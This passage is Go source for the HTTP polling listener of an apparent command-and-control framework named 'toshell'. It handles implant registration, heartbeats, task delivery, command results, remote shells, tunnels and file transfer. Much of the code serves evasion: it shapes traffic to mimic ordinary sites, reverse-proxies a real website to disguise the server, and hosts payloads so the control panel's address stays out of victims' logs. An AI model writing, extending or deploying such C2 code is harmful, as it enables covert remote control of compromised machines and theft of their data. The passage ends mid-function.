package listener

import (
	"crypto/rand"
	"crypto/subtle"
	"crypto/tls"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httputil"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"time"

	"toshell/internal/common/crypto"
	"toshell/internal/common/protocol"
	"toshell/internal/common/tunnel"
	"toshell/internal/common/types"
	"toshell/internal/server/config"
	"toshell/internal/server/logging"
	"toshell/internal/server/mimicry"
	"toshell/internal/server/session"
)

// HTTPListener 实现基于 HTTP 轮询的 C2 通道
// Implant 通过 HTTP POST 注册/心跳/提交结果，通过 HTTP GET 拉取任务
type HTTPListener struct {
	server           *http.Server
	sessionMgr       *session.Manager
	taskMgr          TaskManager
	encryptor        *crypto.Encryptor
	cfg              *config.ListenerConfig
	stopChan         chan struct{}
	stopOnce         sync.Once
	heartbeatTimeout time.Duration
	shellControl     map[string]*shellSession
	shellMu          sync.RWMutex
	onTaskResult     TaskEventCallback
	onSessionDead    func(sessionID string)
	onSessionOnline  func(info *types.SessionInfo)
	mimicryMu        sync.RWMutex
	mimicry          *mimicry.Profile // 流量拟态模板：整形响应头 + 根路径诱饵（支持热更新）
	// downQueue 下行帧队列（sessionID → 已加密帧列表）：HTTP 轮询模式下
	// 服务端无法主动推送，shell 指令 / 隧道 / 文件上传指令在此排队，
	// 植入端下次心跳时批量取走。
	downMu    sync.Mutex
	downQueue map[string][][]byte

	// payloadHost 载荷托管处理器（v1.4.3 #15b-B）：把"下载载荷"从面板端口搬到
	// 监听器端口，路径形如 /<prefix>/<token>/<文件名>，URL 里不出现面板入口。
	// 入参 rest 是前缀之后的子路径（不含前导斜杠）；返回 false = 不认识，
	// 由调用方回退到拟态响应（与"路径不存在"不可区分）。
	payloadHost func(w http.ResponseWriter, r *http.Request, rest string) bool

	// certFile / certFP（v1.5.0）：本次实际生效的证书路径与指纹。
	// cert_file 为空时会落成自动生成的自签证书，健康接口/日志据此如实回显
	// "这次到底给的是哪份证书"，排查 TLS 问题不用再猜。
	certFile string
	certFP   string

	// ─── 会话令牌（审计 M2）───────────────────────────────────────────────
	// sessionID → 每次注册时生成的 32 字节随机 hex token。
	//
	// 为什么需要：HTTP 轮询的 /task 是 GET，靠 session_id 查询参数拉任务，
	// 而 session_id 会出现在控制台/截图/日志里。没有令牌时任何知道 session_id
	// 的人都能 GET /task 把任务"抢走"（GetNext 会把它置为 sent），植入端再也
	// 拿不到。令牌由**注册响应**下发（响应本身经 AES-GCM 加密），只给真正
	// 完成注册的植入端，等价于"每次上线一个会话凭据"。
	//
	// 生命周期：注册时生成并覆盖旧值；会话被删除后由 pruneSessionTokens 清理；
	// 缺 token / token 不匹配一律 403 且绝不调用 GetNext（不能 fail-open）。
	tokenMu       sync.RWMutex
	sessionTokens map[string]string
}

// ─── 轮询请求体的体积上限（审计 M4）───────────────────────────────────────────
const (
	// maxPollSmallBodyBytes 注册/心跳这类小 JSON 请求体的上限。
	// 64 KiB 足够容纳最长的注册帧（主机名/用户名/进程名/多个 IP/MAC + JSON），
	// 同时把"未认证大 body 打爆内存"的成本压到可以忽略。
	maxPollSmallBodyBytes int64 = 64 << 10 // 64 KiB
	// maxPollChunkBodyBytes 结果/隧道/Shell/文件分片这类确实要传大块的请求体上限。
	// 取 16 MiB：与 TCP/WS 通道既有的 maxFrameSize（16 MiB）对齐，并且高于
	// protocol.MaxPayloadSize（10 MiB）+ AEAD/JSON/Base64 包装的合理开销；
	// 再大就说明不是合法帧。压缩炸弹由 decompressData 的 32 MiB 上限兜底。
	maxPollChunkBodyBytes int64 = 16 << 20 // 16 MiB
)

// readPollBody 读取请求体并施加体积上限（审计 M4）。
// 超限返回 413（不是 200、也不是 500），调用方必须立即返回、不再继续解析。
func readPollBody(w http.ResponseWriter, r *http.Request, limit int64) ([]byte, bool) {
	r.Body = http.MaxBytesReader(w, r.Body, limit)
	body, err := io.ReadAll(r.Body)
	if err != nil {
		var tooLarge *http.MaxBytesError
		if errors.As(err, &tooLarge) {
			http.Error(w, fmt.Sprintf("request body too large (limit %d bytes)", limit), http.StatusRequestEntityTooLarge)
			return nil, false
		}
		http.Error(w, "Bad request", http.StatusBadRequest)
		return nil, false
	}
	return body, true
}

// decompressPollBody 解压轮询帧，并把解压失败转成明确的状态码（审计 M7）。
// 超限回 413，其余解压/解析错误回 400 —— 绝不静默使用截断数据。
func decompressPollBody(w http.ResponseWriter, decrypted []byte) ([]byte, bool) {
	decompressed, err := decompressData(decrypted)
	if err != nil {
		if errors.Is(err, errDecompressedTooLarge) {
			http.Error(w, "decompressed frame too large", http.StatusRequestEntityTooLarge)
			return nil, false
		}
		http.Error(w, "Invalid packet", http.StatusBadRequest)
		return nil, false
	}
	return decompressed, true
}

type shellSession struct {
	stopChan chan struct{}
}

// NewHTTPListener 创建 HTTP 轮询监听器
func NewHTTPListener(cfg *config.ListenerConfig, sessMgr *session.Manager, taskMgr TaskManager) (*HTTPListener, error) {
	key := []byte(cfg.EncryptionKey)
	enc, err := crypto.NewAESEncryptor(key)
	if err != nil {
		return nil, fmt.Errorf("failed to create encryptor: %w", err)
	}

	timeout := cfg.HeartbeatTimeout
	if timeout == 0 {
		timeout = 60 * time.Second
	}

	return &HTTPListener{
		sessionMgr:       sessMgr,
		taskMgr:          taskMgr,
		encryptor:        enc,
		cfg:              cfg,
		stopChan:         make(chan struct{}),
		heartbeatTimeout: timeout,
		shellControl:     make(map[string]*shellSession),
		mimicry:          mimicry.ByName(cfg.MimicryProfile),
		downQueue:        make(map[string][][]byte),
		sessionTokens:    make(map[string]string),
	}, nil
}

// issueSessionToken 为会话生成新的 32 字节随机令牌（hex，64 字符），覆盖旧值。
//
// 调用点只有 handleRegisterHTTP：注册帧是 AES-GCM 加密的，能解出来就说明
// 持有协议密钥（等同已有认证），这是唯一可以"发放凭据"的路径。
func (l *HTTPListener) issueSessionToken(sessionID string) (string, error) {
	raw := make([]byte, 32)
	if _, err := rand.Read(raw); err != nil {
		return "", fmt.Errorf("generate session token: %w", err)
	}
	token := hex.EncodeToString(raw)
	l.tokenMu.Lock()
	if l.sessionTokens == nil {
		l.sessionTokens = make(map[string]string)
	}
	l.sessionTokens[sessionID] = token
	l.tokenMu.Unlock()
	return token, nil
}

// sessionToken 返回会话当前的服务端令牌（不存在时 ok=false）。
func (l *HTTPListener) sessionToken(sessionID string) (string, bool) {
	l.tokenMu.RLock()
	defer l.tokenMu.RUnlock()
	token, ok := l.sessionTokens[sessionID]
	return token, ok && token != ""
}

// verifySessionToken 校验请求携带的令牌是否与会话的服务端令牌一致。
//
// 缺失 token、会话没有令牌（老载荷/未注册）、长度不符、内容不符 —— 全部 false，
// 调用方必须 403 且不得继续调用 GetNext。常量时间比较避免逐字节计时侧信道。
func (l *HTTPListener) verifySessionToken(sessionID, token string) bool {
	if sessionID == "" || token == "" {
		return false
	}
	want, ok := l.sessionToken(sessionID)
	if !ok {
		return false
	}
	return subtle.ConstantTimeCompare([]byte(want), []byte(token)) == 1
}

// pruneSessionTokens 清理已不存在会话的令牌（会话被删除/过期后回收内存）。
// 由 heartbeatChecker 的 5s 周期顺带执行，避免为它单开一个 goroutine。
func (l *HTTPListener) pruneSessionTokens() {
	if l.sessionMgr == nil {
		return
	}
	l.tokenMu.Lock()
	defer l.tokenMu.Unlock()
	for sid := range l.sessionTokens {
		if _, err := l.sessionMgr.Get(sid); err != nil {
			delete(l.sessionTokens, sid)
		}
	}
}

// queueDown 把一帧加密后加入会话的下行队列（HTTP 轮询模式的服务端→植入端通道）。
func (l *HTTPListener) queueDown(sessionID string, packet *protocol.Packet) error {
	data := encodePacket(packet)
	compressed, _ := compress(data)
	encrypted, err := l.encryptor.Encrypt(compressed)
	if err != nil {
		return err
	}
	l.downMu.Lock()
	defer l.downMu.Unlock()
	q := l.downQueue[sessionID]
	if len(q) >= 512 {
		return fmt.Errorf("down queue full for session %s", sessionID)
	}
	l.downQueue[sessionID] = append(q, encrypted)
	return nil
}

// popDown 弹出会话下行队列中的帧（每次最多 maxFrames 帧 / maxBytes 字节）。
func (l *HTTPListener) popDown(sessionID string, maxFrames, maxBytes int) []string {
	l.downMu.Lock()
	defer l.downMu.Unlock()
	q := l.downQueue[sessionID]
	if len(q) == 0 {
		return nil
	}
	n := len(q)
	if n > maxFrames {
		n = maxFrames
	}
	var out []string
	total := 0
	for i := 0; i < n && total < maxBytes; i++ {
		out = append(out, base64.StdEncoding.EncodeToString(q[i]))
		total += len(q[i])
	}
	l.downQueue[sessionID] = q[n:]
	if len(q) == n {
		delete(l.downQueue, sessionID)
	}
	return out
}

// SetOnTaskResult sets a callback that will be invoked when a task result is received from implant.
func (l *HTTPListener) SetOnTaskResult(cb TaskEventCallback) {
	l.onTaskResult = cb
}

// SetOnSessionDead 设置 session 断连时的回调函数
func (l *HTTPListener) SetOnSessionDead(cb func(sessionID string)) {
	l.onSessionDead = cb
}

// SetOnSessionOnline 设置 session 上线时的回调函数
func (l *HTTPListener) SetOnSessionOnline(cb func(info *types.SessionInfo)) {
	l.onSessionOnline = cb
}

// SetPayloadHost 注入「载荷托管」处理器（v1.4.3 #15b-B）。
//
// 语义：监听器把 /<prefix>/ 开头的 GET/HEAD 交给 fn；fn 返回 true 表示已写出响应，
// 返回 false 则回落到拟态/404（对外与"该路径不存在"不可区分）。未注入时该路由不注册。
func (l *HTTPListener) SetPayloadHost(fn func(w http.ResponseWriter, r *http.Request, rest string) bool) {
	l.payloadHost = fn
}

// payloadHostPrefix 返回归一化后的托管前缀（空 = 未启用）。
// 只接受 [A-Za-z0-9._-]，非法值一律视为未启用（宁可回退到面板下载，也不注册奇怪路由）。
func (l *HTTPListener) payloadHostPrefix() string {
	if l.cfg == nil || !l.cfg.PayloadHostEnabled || l.payloadHost == nil {
		return ""
	}
	p := strings.Trim(strings.TrimSpace(l.cfg.PayloadHostPrefix), "/")
	if p == "" {
		p = "s"
	}
	for _, r := range p {
		ok := (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9') ||
			r == '.' || r == '_' || r == '-'
		if !ok {
			return ""
		}
	}
	return p
}

// handlePayloadHost 托管下载入口：前缀之后的子路径交给注入的处理器。
func (l *HTTPListener) handlePayloadHost(w http.ResponseWriter, r *http.Request) {
	prefix := l.payloadHostPrefix()
	if prefix == "" {
		l.rootHandler(w, r)
		return
	}
	if r.Method != http.MethodGet && r.Method != http.MethodHead {
		l.rootHandler(w, r)
		return
	}
	rest := strings.TrimPrefix(r.URL.Path, "/"+prefix+"/")
	if rest == "" || rest == r.URL.Path {
		l.rootHandler(w, r)
		return
	}
	if l.payloadHost != nil && l.payloadHost(w, r, rest) {
		return
	}
	l.rootHandler(w, r)
}

// getMimicry 返回当前拟态模板（加锁读取，支持运行时热更新）。
func (l *HTTPListener) getMimicry() *mimicry.Profile {
	l.mimicryMu.RLock()
	defer l.mimicryMu.RUnlock()
	if l.mimicry == nil {
		return mimicry.Default()
	}
	return l.mimicry
}

// UpdateMimicry 运行时切换流量拟态模板（配置热更新时由服务器调用）。
func (l *HTTPListener) UpdateMimicry(name string) {
	l.mimicryMu.Lock()
	l.mimicry = mimicry.ByName(name)
	l.mimicryMu.Unlock()
}

func (l *HTTPListener) Start() error {
	mux := http.NewServeMux()
	mux.HandleFunc("/register", l.handleRegisterHTTP)
	mux.HandleFunc("/heartbeat", l.handleHeartbeatHTTP)
	mux.HandleFunc("/task", l.handleTaskHTTP)
	mux.HandleFunc("/result", l.handleResultHTTP)
	mux.HandleFunc("/tunnel", l.handleTunnelHTTP)
	mux.HandleFunc("/shell", l.handleShellHTTP)
	mux.HandleFunc("/file", l.handleFileHTTP)
	mux.HandleFunc("/file/pull", l.handleFilePullHTTP)
	// 载荷托管（v1.4.3 #15b-B）：/s/<token>/<文件名> 由监听器端口直接下发，
	// 目标机的命令行/日志里不再出现面板端口与 /api/v1/implant/payload/。
	if prefix := l.payloadHostPrefix(); prefix != "" {
		mux.HandleFunc("/"+prefix+"/", l.handlePayloadHost)
	}
	// 根路径兜底：所有非 C2 路径的探测请求返回拟态内容。
	// 配置了 mimicry_site 时反向代理到目标网站（与真实站一致）；
	// 否则返回静态拟态模板。每次请求取当前配置，支持运行时热更新。
	mux.HandleFunc("/", l.rootHandler)

	host := l.cfg.Host
	if host == "" {
		host = "0.0.0.0"
	}
	addr := fmt.Sprintf("%s:%d", host, l.cfg.Port)

	// 同步绑定端口：bind 失败（端口占用等）立即返回错误，
	// 而不是在 goroutine 里静默失败（否则 API 层会误报"已启动"）。
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		return fmt.Errorf("failed to listen on %s: %w", addr, err)
	}

	l.server = &http.Server{
		Addr:         addr,
		Handler:      mux,
		ReadTimeout:  60 * time.Second,
		WriteTimeout: 60 * time.Second,
		IdleTimeout:  120 * time.Second,
	}

	scheme := "http"
	// TLS 是否"应该"生效：显式 tls_enabled 或协议就是 https。
	// 旧实现只在 cert_file/key_file 都非空时才包 TLS，否则静默按明文起服务 ——
	// 于是按 https 构建的载荷拿 TLS 握手打明文端口，永远上不了线（v1.5.0 修复）。
	wantTLS := l.cfg.TLSEnabled || strings.EqualFold(strings.TrimSpace(l.cfg.Protocol), "https")
	if wantTLS {
		certFile, keyFile, generated, cerr := ensureListenerCert(l.cfg.CertFile, l.cfg.KeyFile, l.cfg.Host, l.cfg.PublicHost)
		if cerr != nil {
			ln.Close()
			return fmt.Errorf("listener.protocol=https/tls_enabled=true 但无法启用 TLS: %w", cerr)
		}
		cert, lerr := tls.LoadX509KeyPair(certFile, keyFile)
		if lerr != nil {
			ln.Close()
			return fmt.Errorf("failed to load TLS cert (%s): %w", certFile, lerr)
		}
		l.certFile = certFile
		l.certFP = certFingerprintPEM(certFile)
		if generated {
			logging.Warn("listener", "TLS 已启用但未配置 listener.cert_file/key_file：已生成自签证书 %s（植入端不校验证书，可直接用；要换成正式证书请填写 cert_file/key_file）", certFile)
		}
		scheme = "https"
		ln = tls.NewListener(ln, &tls.Config{
			Certificates: []tls.Certificate{cert},
			MinVersion:   tls.VersionTLS12,
		})
	}
	fmt.Printf("[INFO] [http-listener] HTTP polling listener started on %s://%s (mimicry=%s)\n", scheme, addr, l.cfg.MimicryProfile)
	if scheme == "https" {
		fmt.Printf("[INFO] [http-listener] TLS active: cert=%s sha256=%s\n", l.certFile, l.certFP)
	}

	go func() {
		err := l.server.Serve(ln)
		if err != nil && err != http.ErrServerClosed {
			fmt.Printf("[ERROR] [http-listener] %v\n", err)
		}
	}()

	// 心跳判死（对齐 TCP/WS 监听器）：HTTP 轮询会话断连后若无心跳，
	// 由 checker 定期扫描标记 dead 并触发 onSessionDead，回收僵尸会话。
	// 此前缺失导致 HTTP 会话失联后永久残留 active。
	go l.heartbeatChecker()

	return nil
}

// heartbeatChecker 周期性检查会话心跳超时，标记 dead 并触发 onSessionDead。
// 判活统一走 Session.IsAlive：阈值 = max(heartbeat_timeout, 3×实测心跳间隔)（P0-1）。
func (l *HTTPListener) heartbeatChecker() {
	ticker := time.NewTicker(5 * time.Second)
	defer ticker.Stop()
	for {
		select {
		case <-l.stopChan:
			return
		case <-ticker.C:
			l.checkHeartbeats()
		}
	}
}

func (l *HTTPListener) checkHeartbeats() {
	// 顺带回收已删除会话的令牌（不应答、不影响判活逻辑）。
	l.pruneSessionTokens()
	sessions := l.sessionMgr.List()
	now := time.Now()
	for _, sess := range sessions {
		if sess == nil || sess.Info == nil {
			continue
		}
		sess.ObserveHeartbeat()
		if sess.Info.Status == "dead" {
			continue
		}
		if !sess.IsAlive() {
			fmt.Printf("[INFO] [http-listener] Session %s timed out (last seen: %v ago, timeout: %v)\n",
				sess.Info.ID, now.Sub(sess.LastSeen).Round(time.Second), sess.EffectiveTimeout().Round(time.Second))
			sess.Info.Status = "dead"
			l.sessionMgr.ClearConnection(sess.Info.ID)
			if l.onSessionDead != nil {
				l.onSessionDead(sess.Info.ID)
			}
		}
	}
}

// CertFingerprint 返回本次实际生效的证书指纹（未启用 TLS 时为空）。
// 供健康接口/日志如实回显，避免"配置写了 https、实际却是明文"这类哑失败。
func (l *HTTPListener) CertFingerprint() string {
	if l == nil {
		return ""
	}
	return l.certFP
}

func (l *HTTPListener) Stop() {
	l.stopOnce.Do(func() {
		close(l.stopChan)
		if l.server != nil {
			l.server.Close()
		}
	})
}

// ─── 根路径兜底（静态拟态 / 指定网站反向代理）──────────────────────────

var (
	siteProxyMu sync.Mutex
	siteProxies = map[string]*httputil.ReverseProxy{}
)

// rootHandler 非 C2 路径统一入口：mimicry_site 配置时反向代理目标站，
// 否则返回静态拟态模板。
func (l *HTTPListener) rootHandler(w http.ResponseWriter, r *http.Request) {
	site := strings.TrimSpace(l.cfg.MimicrySite)
	if site != "" {
		l.siteProxy(w, r, site)
		return
	}
	l.getMimicry().DecoyHandler().ServeHTTP(w, r)
}

// siteProxy 把请求反向代理到伪装目标站，使监听器看起来与目标站完全一致。
// 代理实例按 URL 缓存；回源失败时回退静态诱饵，避免暴露。
func (l *HTTPListener) siteProxy(w http.ResponseWriter, r *http.Request, site string) {
	target, err := url.Parse(site)
	if err != nil || (target.Scheme != "http" && target.Scheme != "https") {
		l.getMimicry().DecoyHandler().ServeHTTP(w, r)
		return
	}

	siteProxyMu.Lock()
	p, ok := siteProxies[site]
	if !ok {
		p = httputil.NewSingleHostReverseProxy(target)
		p.ErrorHandler = func(w http.ResponseWriter, r *http.Request, _ error) {
			l.getMimicry().DecoyHandler().ServeHTTP(w, r)
		}
		siteProxies[site] = p
	}
	siteProxyMu.Unlock()

	r.Host = target.Host
	p.ServeHTTP(w, r)
}

// ─── HTTP Handlers ────────────────────────────────────────────────────────────

func (l *HTTPListener) handleRegisterHTTP(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "Method not allowed", http.StatusMethodNotAllowed)
		return
	}
	if l.getMimicry() != nil {
		l.getMimicry().Shape(w)
	}

	body, ok := readPollBody(w, r, maxPollSmallBodyBytes)
	if !ok {
		return
	}

	decrypted, err := l.encryptor.Decrypt(body)
	if err != nil {
		http.Error(w, "Unauthorized", http.StatusUnauthorized)
		return
	}

	decompressed, ok := decompressPollBody(w, decrypted)
	if !ok {
		return
	}

	packet, err := parsePacket(decompressed)
	if err != nil || packet == nil {
		http.Error(w, "Invalid packet", http.StatusBadRequest)
		return
	}

	var reg protocol.Register
	if err := json.Unmarshal(packet.Payload, &reg); err != nil {
		http.Error(w, "Invalid register data", http.StatusBadRequest)
		return
	}

	sessionID := fmt.Sprintf("%x", packet.ID)
	sess := buildSessionInfo(packet, reg, "http", l.cfg.ID, r.RemoteAddr)

	if err := l.sessionMgr.Add(sess); err != nil {
		// 重连：若此前被判 dead，本次重新上线要广播复活
		wasDead := false
		if existing, gerr := l.sessionMgr.Get(sessionID); gerr == nil && existing != nil {
			wasDead = existing.Info == nil || existing.Info.Status == "dead" || existing.Info.Status == "asleep"
		}
		l.sessionMgr.Update(sessionID, sess)
		if wasDead && l.onSessionOnline != nil {
			l.onSessionOnline(sess)
		}
	} else if l.onSessionOnline != nil {
		// 新会话上线：触发 webhook/WS 通知
		l.onSessionOnline(sess)
	}

	fmt.Printf("[INFO] [http-listener] Implant registered: %s (%s@%s)\n", sessionID, reg.Username, reg.Hostname)

	// 审计 M2：每次注册发放（覆盖）该会话的 HTTP 轮询令牌。令牌只出现在
	// 这个加密响应里 —— 之后 /task 拉取必须带上它，否则 403。
	token, err := l.issueSessionToken(sessionID)
	if err != nil {
		http.Error(w, "Internal error", http.StatusInternalServerError)
		return
	}
	ackPayload, _ := json.Marshal(map[string]string{
		"status":        "registered",
		"session_id":    sessionID,
		"session_token": token,
	})

	ack := &protocol.Packet{
		Magic:     [4]byte{'T', 'S', 'H', 'L'},
		Version:   protocol.Version,
		Type:      protocol.TypeAck,
		ID:        packet.ID,
		Timestamp: uint64(time.Now().UnixMilli()),
		Payload:   ackPayload,
	}

	resp := encodePacket(ack)
	compressed, _ := compress(resp)
	encrypted, _ := l.encryptor.Encrypt(compressed)

	w.Header().Set("Content-Type", "application/octet-stream")
	w.Write(encrypted)
}

func (l *HTTPListener) handleHeartbeatHTTP(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "Method not allowed", http.StatusMethodNotAllowed)
		return
	}
	if l.getMimicry() != nil {
		l.getMimicry().Shape(w)
	}

	body, ok := readPollBody(w, r, maxPollSmallBodyBytes)
	if !ok {
		return
	}

	decrypted, err := l.encryptor.Decrypt(body)
	if err != nil {
		http.Error(w, "Unauthorized", http.StatusUnauthorized)
		return
	}

	decompressed, ok := decompressPollBody(w, decrypted)
	if !ok {
		return
	}
	packet, err := parsePacket(decompressed)
	if err != nil || packet == nil {
		http.Error(w, "Invalid packet", http.StatusBadRequest)
		return
	}

	sessionID := fmt.Sprintf("%x", packet.ID)

	// 更新心跳
	// 能力位（v1.4.0 S4）：HTTP 轮询通道同样带能力位，写回会话供控制台渲染面板。
	applyHeartbeatModules(l.sessionMgr, sessionID, packet.Payload)
	if sess, err := l.sessionMgr.Get(sessionID); err == nil && sess != nil {
		now := time.Now()
		sess.LastSeen = now
		sess.Info.LastSeen = now
	}

	// 会话热迁移（重连续传）：轮询通道重连后，把超过心跳超时仍无结果的
	// sent 任务重新入队，随本次心跳批量下发（断连导致结果丢失的重试）。
	if l.taskMgr != nil {
		l.taskMgr.RequeueSent(sessionID, l.heartbeatTimeout)
	}

	// 携带待执行任务（批量：HTTP 心跳间隔较长，一次下发所有积压任务，
	// 避免多任务排队数分钟才执行，表现为"功能无响应"）
	tasks := l.taskMgr.GetNextBatch(sessionID, 16)

	// 会话热迁移（重连续传）：file_download 断点续传 —— 服务端已有部分分块
	// 时，在任务 Data 注入 resume 信息（transfer_id + offset），植入端从
	// 断点继续发送剩余分块，而非全量重传。
	if len(tasks) > 0 && l.taskMgr != nil {
		for _, t := range tasks {
			if t.TaskType != "file_download" {
				continue
			}
			if st, ok := l.taskMgr.GetTransfer(t.ID); ok && st.Received > 0 && st.Received < st.Size {
				resume, _ := json.Marshal(map[string]interface{}{
					"resume":      true,
					"transfer_id": st.TransferID,
					"offset":      st.Received,
				})
				t.Data = string(resume)
				logging.Info("listener", "Hot-migrate: HTTP resume file download task %d at offset %d (transfer %s)", t.ID, st.Received, st.TransferID)
			}
		}
	}

	// 组装响应：任务列表（如有）+ 下行帧（shell/隧道/文件指令）
	respObj := map[string]interface{}{"status": "ok", "has_task": false}
	if len(tasks) > 0 {
		respObj["has_task"] = true
		// 兼容单任务字段（旧版植入端）
		if len(tasks) == 1 {
			respObj["task"] = protocol.Task{
				ID:       tasks[0].ID,
				TaskType: tasks[0].TaskType,
				Command:  tasks[0].Command,
				Args:     tasks[0].Args,
				Timeout:  tasks[0].Timeout,
				Path:     tasks[0].Path,
				PID:      tasks[0].PID,
				Data:     tasks[0].Data,
			}
		}
		// 多任务数组（新版植入端逐个执行）
		taskList := make([]protocol.Task, 0, len(tasks))
		for _, t := range tasks {
			taskList = append(taskList, protocol.Task{
				ID:       t.ID,
				TaskType: t.TaskType,
				Command:  t.Command,
				Args:     t.Args,
				Timeout:  t.Timeout,
				Path:     t.Path,
				PID:      t.PID,
				Data:     t.Data,
			})
		}
		respObj["tasks"] = taskList
	}
	if down := l.popDown(sessionID, 128, 1<<20); len(down) > 0 {
		respObj["down"] = down
	}
	responsePayload, _ := json.Marshal(respObj)

	ack := &protocol.Packet{
		Magic:     [4]byte{'T', 'S', 'H', 'L'},
		Version:   protocol.Version,
		Type:      protocol.TypeAck,
		ID:        packet.ID,
		Timestamp: uint64(time.Now().UnixMilli()),
		Payload:   responsePayload,
	}

	resp := encodePacket(ack)
	compressed, _ := compress(resp)
	encrypted, _ := l.encryptor.Encrypt(compressed)

	w.Header().Set("Content-Type", "application/octet-stream")
	w.Write(encrypted)
}

func (l *HTTPListener) handleTaskHTTP(w http.ResponseWriter, r *http.Request) {
	// GET: implant 拉取待执行任务
	if r.Method == http.MethodGet {
		if l.mimicry != nil {
			l.mimicry.Shape(w)
		}
		sessionID := r.URL.Query().Get("session_id")
		if sessionID == "" {
			http.Error(w, "Missing session_id", http.StatusBadRequest)
			return
		}

		// 审计 M2：校验注册时下发的会话令牌。缺失/不匹配一律 403，且**必须**
		// 在校验通过后才调用 GetNext —— GetNext 会把任务置为 sent 并取走，
		// "先取任务再校验"等于没修（任务已经被抢走了）。
		if !l.verifySessionToken(sessionID, r.URL.Query().Get("token")) {
			http.Error(w, "Forbidden", http.StatusForbidden)
			return
		}

		task, err := l.taskMgr.GetNext(sessionID)
		if err != nil || task == nil {
			resp := &protocol.Packet{
				Magic:     [4]byte{'T', 'S', 'H', 'L'},
				Version:   protocol.Version,
				Type:      protocol.TypeAck,
				Timestamp: uint64(time.Now().UnixMilli()),
				Payload:   []byte(`{"has_task":false}`),
			}
			data := encodePacket(resp)
			compressed, _ := compress(data)
			encrypted, _ := l.encryptor.Encrypt(compressed)
			w.Header().Set("Content-Type", "application/octet-stream")
			w.Write(encrypted)
			return
		}

		taskPayload, _ := json.Marshal(protocol.Task{
			ID:       task.ID,
			TaskType: task.TaskType,
			Command:  task.Command,
			Args:     task.Args,
			Timeout:  task.Timeout,
			Path:     task.Path,
			PID:      task.PID,
			Data:     task.Data,
		})

		resp := &protocol.Packet{
			Magic:     [4]byte{'T', 'S', 'H', 'L'},
			Version:   protocol.Version,
			Type:      protocol.TypeTask,
			Timestamp: uint64(time.Now().UnixMilli()),
			Payload:   taskPayload,
		}
		data := encodePacket(resp)
		compressed, _ := compress(data)
		encrypted, _ := l.encryptor.Encrypt(compressed)

		w.Header().Set("Content-Type", "application/octet-stream")
		w.Write(encrypted)
		return
	}

	http.Error(w, "Method not allowed", http.StatusMethodNotAllowed)
}

func (l *HTTPListener) handleResultHTTP(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "Method not allowed", http.StatusMethodNotAllowed)
		return
	}
	if l.getMimicry() != nil {
		l.getMimicry().Shape(w)
	}

	// 结果帧可能携带大段命令输出（protocol.MaxPayloadSize=10 MiB），
	// 因此用 16 MiB 而不是 64 KiB —— 上限必须高于合法业务量，否则正常
	// 大输出会被 413 打断。
	body, ok := readPollBody(w, r, maxPollChunkBodyBytes)
	if !ok {
		return
	}

	decrypted, err := l.encryptor.Decrypt(body)
	if err != nil {
		http.Error(w, "Unauthorized", http.StatusUnauthorized)
		return
	}

	decompressed, ok := decompressPollBody(w, decrypted)
	if !ok {
		return
	}
	packet, err := parsePacket(decompressed)
	if err != nil || packet == nil {
		http.Error(w, "Invalid packet", http.StatusBadRequest)
		return
	}

	sessionID := fmt.Sprintf("%x", packet.ID)
	if sess, err := l.sessionMgr.Get(sessionID); err == nil && sess != nil {
		sess.LastSeen = time.Now()
	}

	var result protocol.Result
	if err := json.Unmarshal(packet.Payload, &result); err != nil {
		http.Error(w, "Invalid result", http.StatusBadRequest)
		return
	}

	fmt.Printf("[INFO] [http-listener] Task %d completed: exit=%d\n", result.TaskID, result.ExitCode)
	if l.taskMgr != nil {
		if result.ExitCode == 0 && result.Error == "" {
			l.taskMgr.Complete(result.TaskID, result.ExitCode, result.Output, result.Error)
		} else {
			errMsg := result.Error
			if errMsg == "" && result.ExitCode != 0 {
				errMsg = fmt.Sprintf("exit code %d", result.ExitCode)
			}
			l.taskMgr.FailWithResult(result.TaskID, result.ExitCode, result.Output, errMsg)
		}
	}

	// Notify via callback (WebSocket broadcast to frontend)
	if l.onTaskResult != nil {
		taskType := result.TaskType
		if taskType == "" {
			if ti, tiErr := l.taskMgr.Get(result.TaskID); tiErr == nil && ti != nil {
				taskType = ti.TaskType
			}
		}
		eventType := "task_completed"
		if result.Error != "" || result.ExitCode != 0 {
			eventType = "task_failed"
		}
		l.onTaskResult(eventType, result.TaskID, sessionID, taskType, result.ExitCode, result.Output, result.Error)
	}

	w.Header().Set("Content-Type", "application/json")
	w.Write([]byte(`{"status":"ok"}`))
}

func (l *HTTPListener) handleTunnelHTTP(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "Method not allowed", http.StatusMethodNotAllowed)
		return
	}
	if l.getMimicry() != nil {
		l.getMimicry().Shape(w)
	}

	body, ok := readPollBody(w, r, maxPollChunkBodyBytes)
	if !ok {
		return
	}

	decrypted, err := l.encryptor.Decrypt(body)
	if err != nil {
		http.Error(w, "Unauthorized", http.StatusUnauthorized)
		return
	}

	decompressed, ok := decompressPollBody(w, decrypted)
	if !ok {
		return
	}
	packet, err := parsePacket(decompressed)
	if err != nil || packet == nil {
		http.Error(w, "Invalid packet", http.StatusBadRequest)
		return
	}

	sessionID := fmt.Sprintf("%x", packet.ID)
	sess, err := l.sessionMgr.Get(sessionID)
	if err != nil || sess == nil {
		http.Error(w, "Session not found", http.StatusNotFound)
		return
	}

	sess.LastSeen = time.Now()

	if len(packet.Payload) >= 4 {
		dataLen := binary.BigEndian.Uint32(packet.Payload[:4])
		if len(packet.Payload) >= 4+int(dataLen) {
			tunnelData := packet.Payload[4 : 4+int(dataLen)]
			tunnelPacket := parseTunnelData(tunnelData)
			if tunnelPacket != nil {
				sess.DispatchTunnelData(tunnelPacket)
			}
		}
	}

	w.Header().Set("Content-Type", "application/json")
	w.Write([]byte(`{"status":"ok"}`))
}

func (l *HTTPListener) handleShellHTTP(w http.ResponseWriter, r *http.Request) {
	// shell 数据通过 POST 传递
	if r.Method != http.MethodPost {
		http.Error(w, "Method not allowed", http.StatusMethodNotAllowed)
		return
	}
	if l.getMimicry() != nil {
		l.getMimicry().Shape(w)
	}

